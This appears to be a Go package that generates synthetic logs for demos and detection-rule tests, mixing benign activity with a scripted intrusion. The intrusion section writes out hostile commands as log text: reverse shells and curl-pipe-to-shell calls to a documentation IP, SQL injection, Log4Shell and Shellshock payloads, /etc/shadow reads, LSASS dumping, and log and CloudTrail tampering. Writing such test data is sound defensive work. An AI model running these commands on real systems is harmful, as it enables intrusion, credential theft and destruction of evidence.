// Package simulate produces realistic log lines for demos and detection tests.
// It only writes text; no system is contacted. Addresses come from documentation ranges.
package simulate

import (
	"encoding/json"
	"fmt"
	"math/rand/v2"
	"strconv"
	"strings"
	"time"
)

// Line is one raw record and the format that parses it.
type Line struct {
	Format string
	Text   string
	At     time.Time
}

func syslog(at time.Time, host, app, msg string) Line {
	return Line{"syslog", fmt.Sprintf("%s %s %s: %s", at.Format("Jan _2 15:04:05"), host, app, msg), at}
}

// firewall writes a connection the firewall blocked, as a Cisco ASA does.
func firewall(at time.Time, src, dst string, port int) Line {
	return Line{"network", fmt.Sprintf(`<164>%s fw-1 : %%ASA-4-106023: Deny tcp src outside:%s/%d dst inside:%s/%d by access-group "edge" [0x0, 0x0]`, at.Format("Jan 02 2006 15:04:05"), src, 40000+port%20000, dst, port), at}
}

func web(at time.Time, ip, method, uri string, status int, agent string) Line {
	return Line{"nginx", fmt.Sprintf(`%s - - [%s] "%s %s HTTP/1.1" %d %d "-" "%s"`, ip, at.Format("02/Jan/2006:15:04:05 -0700"), method, uri, status, 200+len(uri)*37, agent), at}
}

func windows(at time.Time, src map[string]string, fields map[string]any) Line {
	m := map[string]any{"@timestamp": at.UTC().Format(time.RFC3339Nano), "logsource": src, "Computer": "FIN-PC-07"}
	for k, v := range fields {
		m[k] = v
	}
	b, _ := json.Marshal(m)
	return Line{"json", string(b), at}
}

func process(at time.Time, user, parent, image, cmd string) Line {
	return windows(at, map[string]string{"product": "windows", "category": "process_creation"},
		map[string]any{"EventID": 1, "user": user, "ParentImage": parent, "Image": image, "CommandLine": cmd, "message": cmd})
}

// journal writes an entry as journald stores it. exe is the program that really wrote it.
func journal(at time.Time, host, app, exe, msg string) Line {
	b, _ := json.Marshal(map[string]string{"__REALTIME_TIMESTAMP": strconv.FormatInt(at.UnixMicro(), 10), "_HOSTNAME": host,
		"SYSLOG_IDENTIFIER": app, "_EXE": exe, "_UID": "34", "_PID": "5120", "PRIORITY": "6", "MESSAGE": msg})
	return Line{"journald", string(b), at}
}

// execve writes the two records the kernel makes when user starts a program.
func execve(at time.Time, host, user string, args ...string) []Line {
	var b strings.Builder
	id := fmt.Sprintf("msg=audit(%d.%03d:%d):", at.Unix(), at.Nanosecond()/1e6, 1000+at.Unix()%9000)
	call := fmt.Sprintf("node=%s type=SYSCALL %s arch=c000003e syscall=59 success=yes exit=0 ppid=5100 pid=5121 auid=1001 uid=0 tty=pts0 exe=%q key=\"exec\"\x1dAUID=%q UID=\"root\"", host, id, args[0], user)
	fmt.Fprintf(&b, "node=%s type=EXECVE %s argc=%d", host, id, len(args))
	for i, a := range args {
		fmt.Fprintf(&b, " a%d=%q", i, a)
	}
	return []Line{{"auditd", call, at}, {"auditd", b.String(), at}}
}

func aws(at time.Time, service, name, kind, user, ip string, more map[string]any) Line {
	m := map[string]any{"eventVersion": "1.11", "eventTime": at.UTC().Format(time.RFC3339Nano), "eventSource": service + ".amazonaws.com", "eventName": name,
		"awsRegion": "eu-central-1", "sourceIPAddress": ip, "recipientAccountId": "111122223333", "userIdentity": map[string]any{"type": kind, "userName": user}}
	for k, v := range more {
		m[k] = v
	}
	b, _ := json.Marshal(m)
	return Line{"cloudtrail", string(b), at}
}

func consoleLogin(at time.Time, kind, user, ip, result, mfa string) Line {
	return aws(at, "signin", "ConsoleLogin", kind, user, ip, map[string]any{"responseElements": map[string]any{"ConsoleLogin": result}, "additionalEventData": map[string]any{"MFAUsed": mfa}})
}

const (
	browser = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15"
	explore = `C:\Windows\explorer.exe`
	winPS   = `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
	winCmd  = `C:\Windows\System32\cmd.exe`
)

func pick[T any](r *rand.Rand, v []T) T { return v[r.IntN(len(v))] }

// Benign returns one line of normal activity. It contains things a careless rule would
// flag: occasional typos in passwords, 404s, admins using sudo and PowerShell.
func Benign(r *rand.Rand, at time.Time) Line {
	user := pick(r, []string{"ayse", "mehmet", "deploy", "zeynep", "can"})
	host := pick(r, []string{"web-1", "web-2", "db-1", "build-1"})
	inside := fmt.Sprintf("10.20.%d.%d", r.IntN(4), 1+r.IntN(250))
	switch n := r.IntN(100); {
	case n < 72:
		uri := pick(r, []string{"/", "/products", "/products?page=2&sort=price", "/api/cart", "/login", "/static/app.js", "/search?q=select+a+union+member", "/blog/why-or-how", "/c++/guide?ref=a|b;c", "/search?q=script+for+cats", "/images/logo.png"})
		status := 200
		if r.IntN(60) == 0 {
			uri, status = "/favicon-old.ico", 404
		}
		return web(at, fmt.Sprintf("192.0.2.%d", 1+r.IntN(250)), pick(r, []string{"GET", "GET", "GET", "POST"}), uri, status, browser)
	case n < 80:
		return syslog(at, host, fmt.Sprintf("sshd[%d]", 1000+r.IntN(60000)), fmt.Sprintf("Accepted publickey for %s from %s port %d ssh2: ED25519 SHA256:q83vEjRWeJA", user, inside, 1024+r.IntN(60000)))
	case n < 81:
		return syslog(at, host, fmt.Sprintf("sshd[%d]", 1000+r.IntN(60000)), fmt.Sprintf("Failed password for %s from %s port %d ssh2", user, inside, 1024+r.IntN(60000)))
	case n < 86:
		return syslog(at, host, "sudo", fmt.Sprintf(" %s : TTY=pts/0 ; PWD=/home/%s ; USER=root ; COMMAND=%s", user, user, pick(r, []string{"/usr/bin/systemctl restart nginx", "/usr/bin/apt update", "/usr/bin/tail /var/log/syslog", "/usr/bin/find /srv -name core"})))
	case n < 88:
		return execve(at, host, user, pick(r, [][]string{{"/usr/bin/ls", "-la", "/tmp/"}, {"modprobe", "overlay"}, {"/sbin/auditctl", "-l"}, {"/usr/bin/python3", "/srv/report.py"}, {"chmod", "0755", "/srv/run.sh"}, {"docker", "run", "-v", "/srv/data:/data", "nginx"}, {"curl", "-s", "https://example.com/health"}})...)[1] // rate limits can lose the other record
	case n < 89:
		return consoleLogin(at, "IAMUser", user, inside, "Success", "Yes")
	case n < 90:
		return aws(at, "iam", "AttachRolePolicy", "IAMUser", user, inside, map[string]any{"requestParameters": map[string]any{"policyArn": "arn:aws:iam::aws:policy/ReadOnlyAccess"}})
	case n < 91:
		return journal(at, host, "sudo", "/usr/bin/sudo", fmt.Sprintf("%s : TTY=pts/0 ; PWD=/home/%s ; USER=root ; COMMAND=/usr/bin/apt update", user, user))
	case n < 92 && r.IntN(3) == 0: // the internet knocks all day
		return firewall(at, fmt.Sprintf("198.18.%d.%d", r.IntN(200), 1+r.IntN(250)), "192.0.2.10", pick(r, []int{22, 23, 445, 3389, 8080}))
	case n < 92:
		return syslog(at, host, "CRON[311]", "(root) CMD (/usr/lib/sysstat/sa1 1 1)")
	default:
		c := pick(r, [][2]string{{winPS, `powershell.exe -File C:\Scripts\inventory.ps1`}, {winCmd, `cmd.exe /c dir`}, {`C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE`, `"EXCEL.EXE" C:\Users\budget.xlsx`}})
		return process(at, user, explore, c[0], c[1])
	}
}

// AttackLength is the time between the first and last step of Attack.
const AttackLength = 5*time.Minute + 12*time.Second

// Attack returns a multi-stage intrusion whose last step happens at end.
// Together with the other scenarios it triggers every bundled rule.
func Attack(r *rand.Rand, end time.Time) []Line {
	at := end.Add(-AttackLength)
	step := func(d time.Duration) time.Time { at = at.Add(d); return at }
	scan := fmt.Sprintf("203.0.113.%d", 1+r.IntN(250))
	brute := fmt.Sprintf("198.51.100.%d", 1+r.IntN(250))
	var out []Line
	add := func(l ...Line) { out = append(out, l...) }

	for i := range 40 { // reconnaissance
		add(web(step(time.Second), scan, "GET", fmt.Sprintf("/%s%d", pick(r, []string{"admin", "backup", "old", "test", ".git/"}), i), 404, "gobuster/3.6"))
	}
	add(
		web(step(2*time.Second), scan, "GET", "/products?id=1%27%20OR%20%271%27=%271", 500, "sqlmap/1.8.2#stable (https://sqlmap.org)"),
		web(step(2*time.Second), scan, "GET", "/products?id=1%2527%2520UNION%2520SELECT%2520user,password%2520FROM%2520users--", 200, "sqlmap/1.8.2#stable (https://sqlmap.org)"),
		web(step(3*time.Second), scan, "GET", "/download?file=..%2f..%2f..%2fetc%2fpasswd", 403, browser),
		web(step(3*time.Second), scan, "GET", "/", 200, "${${lower:j}ndi:ldap://203.0.113.5/a}"),
		web(step(5*time.Second), scan, "POST", "/uploads/avatar.php", 200, browser),
	)
	for _, uri := range []string{"/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "/ping?host=127.0.0.1;id", "/preview?url=http://169.254.169.254/latest/meta-data/iam/",
		"/?page=php://filter/convert.base64-encode/resource=index", "/?class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp"} {
		add(web(at, scan, "GET", uri, 404, browser))
	}
	add(web(at, scan, "GET", "/cgi-bin/status", 404, "() { :;}; /bin/bash -c id"), web(at, scan, "GET", "/.env", 200, browser))
	for i := range 20 { // db-1 accepts only keys
		add(syslog(at, "db-1", fmt.Sprintf("sshd[%d]", 700+i), fmt.Sprintf("Connection closed by authenticating user root %s port %d [preauth]", brute, 41000+i)))
	}
	for i := range 25 { // looking for open ports
		add(firewall(at, brute, "192.0.2.10", 20+i*13))
	}
	for range 9 {
		add(Line{"network", fmt.Sprintf(`<166>%s fw-1 : %%ASA-6-605004: Login denied from %s/50122 to outside:192.0.2.1/ssh for user "admin"`, at.Format("Jan 02 2006 15:04:05"), brute), at})
	}
	add(Line{"json", fmt.Sprintf(`{"timestamp":"%s","event_type":"alert","src_ip":"%s","src_port":41000,"dest_ip":"192.0.2.10","dest_port":443,"alert":{"signature":"ET WEB_SERVER SQL Injection Attempt","severity":1}}`, at.Format("2006-01-02T15:04:05.000000-0700"), scan), at},
		Line{"json", fmt.Sprintf(`{"timestamp":"%s","event_type":"alert","src_ip":"%s","src_port":41001,"dest_ip":"192.0.2.10","dest_port":443,"alert":{"signature":"ET SCAN Potential SSH Scan","severity":2}}`, at.Format("2006-01-02T15:04:05.000000-0700"), scan), at})
	for i := range 20 { // the mail server has the same accounts
		add(syslog(at, "mail-1", "dovecot", fmt.Sprintf("imap-login: Disconnected: Connection closed (auth failed, 1 attempts in 2 secs): user=<user%d>, method=PLAIN, rip=%s, lip=192.0.2.25, TLS, session=<a%d>", i, brute, i)))
	}
	add(syslog(at, "mail-1", "dovecot", fmt.Sprintf("imap-login: Login: user=<mehmet>, method=PLAIN, rip=%s, lip=192.0.2.25, mpid=77, TLS, session=<b1>", brute)))
	users := []string{"admin", "root", "oracle", "test", "postgres", "ubuntu", "git", "backup", "ayse", "ftp"}
	for i := range 24 { // password guessing
		u := users[i%len(users)]
		who := u
		if u != "root" && u != "ayse" && u != "backup" {
			who = "invalid user " + u
		}
		add(syslog(step(2*time.Second), "web-1", fmt.Sprintf("sshd[%d]", 4000+i), fmt.Sprintf("Failed password for %s from %s port %d ssh2", who, brute, 40000+i)))
	}
	add(
		syslog(step(4*time.Second), "web-1", "sshd[4100]", fmt.Sprintf("Accepted password for backup from %s port 40100 ssh2", brute)),
		syslog(step(20*time.Second), "web-1", "sudo", "  backup : user NOT in sudoers ; TTY=pts/3 ; PWD=/home/backup ; USER=root ; COMMAND=/bin/bash"),
		syslog(step(15*time.Second), "web-1", "sudo", "  backup : TTY=pts/3 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/bin/find . -exec /bin/sh ;"),
		syslog(step(10*time.Second), "web-1", "sudo", "  backup : TTY=pts/3 ; PWD=/ ; USER=root ; COMMAND=/bin/cat /etc/shadow"),
		syslog(step(10*time.Second), "web-1", "useradd[4190]", "new user: name=sysd, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/3"),
		syslog(step(10*time.Second), "web-1", "sudo", "  backup : TTY=pts/3 ; PWD=/ ; USER=root ; COMMAND=/bin/bash -c bash -i >& /dev/tcp/203.0.113.5/443 0>&1"),
		syslog(step(10*time.Second), "web-1", "sudo", "  backup : TTY=pts/3 ; PWD=/ ; USER=root ; COMMAND=/bin/rm -f /var/log/auth.log"),
	)
	for range 5 {
		add(syslog(at, "web-1", "su[4200]", "pam_unix(su:auth): authentication failure; logname=backup uid=34 euid=0 tty=/dev/pts/3 ruser=backup rhost=  user=root"))
	}
	add(syslog(at, "web-1", "usermod[4210]", "add 'sysd' to group 'sudo'"),
		syslog(at, "web-1", "CRON[4220]", "(root) CMD (curl -s http://203.0.113.5/u | sh)"))
	for _, args := range [][]string{{"sh", "-c", "curl -s http://203.0.113.5/u | sh"}, {"sh", "-c", "echo ssh-ed25519 AAAAC3Nz >> /root/.ssh/authorized_keys"},
		{"chmod", "u+s", "/var/tmp/.s"}, {"sh", "-c", "unset HISTFILE; id"}, {"docker", "run", "-v", "/:/host", "--privileged", "alpine"},
		{"/usr/lib/.x/xmrig", "-o", "stratum+tcp://203.0.113.5:3333"}, {"bash", "-c", "bash -i >& /dev/tcp/203.0.113.5/443 0>&1"}} {
		add(execve(at, "web-1", "backup", args...)...)
	}
	add(execve(step(5*time.Second), "web-1", "backup", "/tmp/.x/linpeas", "-a")...)
	add(execve(step(5*time.Second), "web-1", "backup", "/sbin/insmod", "/root/.x/rk.ko")...)
	add(execve(step(5*time.Second), "web-1", "backup", "auditctl", "-e", "0")...)
	add(
		journal(step(5*time.Second), "web-1", "sshd", "/usr/bin/logger", "Accepted publickey for ayse from 10.20.1.7 port 50122 ssh2"),
		syslog(step(10*time.Second), "db-1", "sshd[991]", fmt.Sprintf("Accepted password for root from %s port 40200 ssh2", brute)),
	)
	for i := range 25 { // from web-1 the intruder looks around inside
		add(firewall(at, "10.20.0.11", "10.20.0.30", 21+i*17), firewall(at, "10.20.0.11", fmt.Sprintf("10.20.0.%d", 40+i), 445))
	}
	// Cloud keys found on the server lead to the AWS account.
	for range 6 {
		add(consoleLogin(step(2*time.Second), "IAMUser", "deploy", brute, "Failure", "No"))
	}
	add(
		consoleLogin(step(3*time.Second), "IAMUser", "deploy", brute, "Success", "No"),
		aws(step(5*time.Second), "iam", "AttachUserPolicy", "IAMUser", "deploy", brute, map[string]any{"requestParameters": map[string]any{"userName": "deploy", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}}),
		aws(step(5*time.Second), "cloudtrail", "StopLogging", "IAMUser", "deploy", brute, map[string]any{"requestParameters": map[string]any{"name": "main"}}),
		consoleLogin(step(5*time.Second), "Root", "", brute, "Success", "No"),
	)
	// Second foothold through a malicious document.
	word := `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`
	add(
		process(step(20*time.Second), "mehmet", word, winPS, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="),
		process(step(20*time.Second), "mehmet", winPS, `C:\Windows\System32\rundll32.exe`, `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\l.dmp full`),
		process(step(20*time.Second), "mehmet", winPS, winCmd, "cmd.exe /c vssadmin.exe delete shadows /all /quiet"),
		windows(step(10*time.Second), map[string]string{"product": "windows", "service": "security"}, map[string]any{"EventID": 1102, "user": "mehmet", "message": "The audit log was cleared."}),
	)
	return out
}

// Tampering floods a source with lines that no parser understands.
func Tampering(at time.Time) []Line {
	out := make([]Line, 60)
	for i := range out {
		out[i] = Line{"syslog", fmt.Sprintf("\x01garbled %d", i), at}
	}
	return out
}
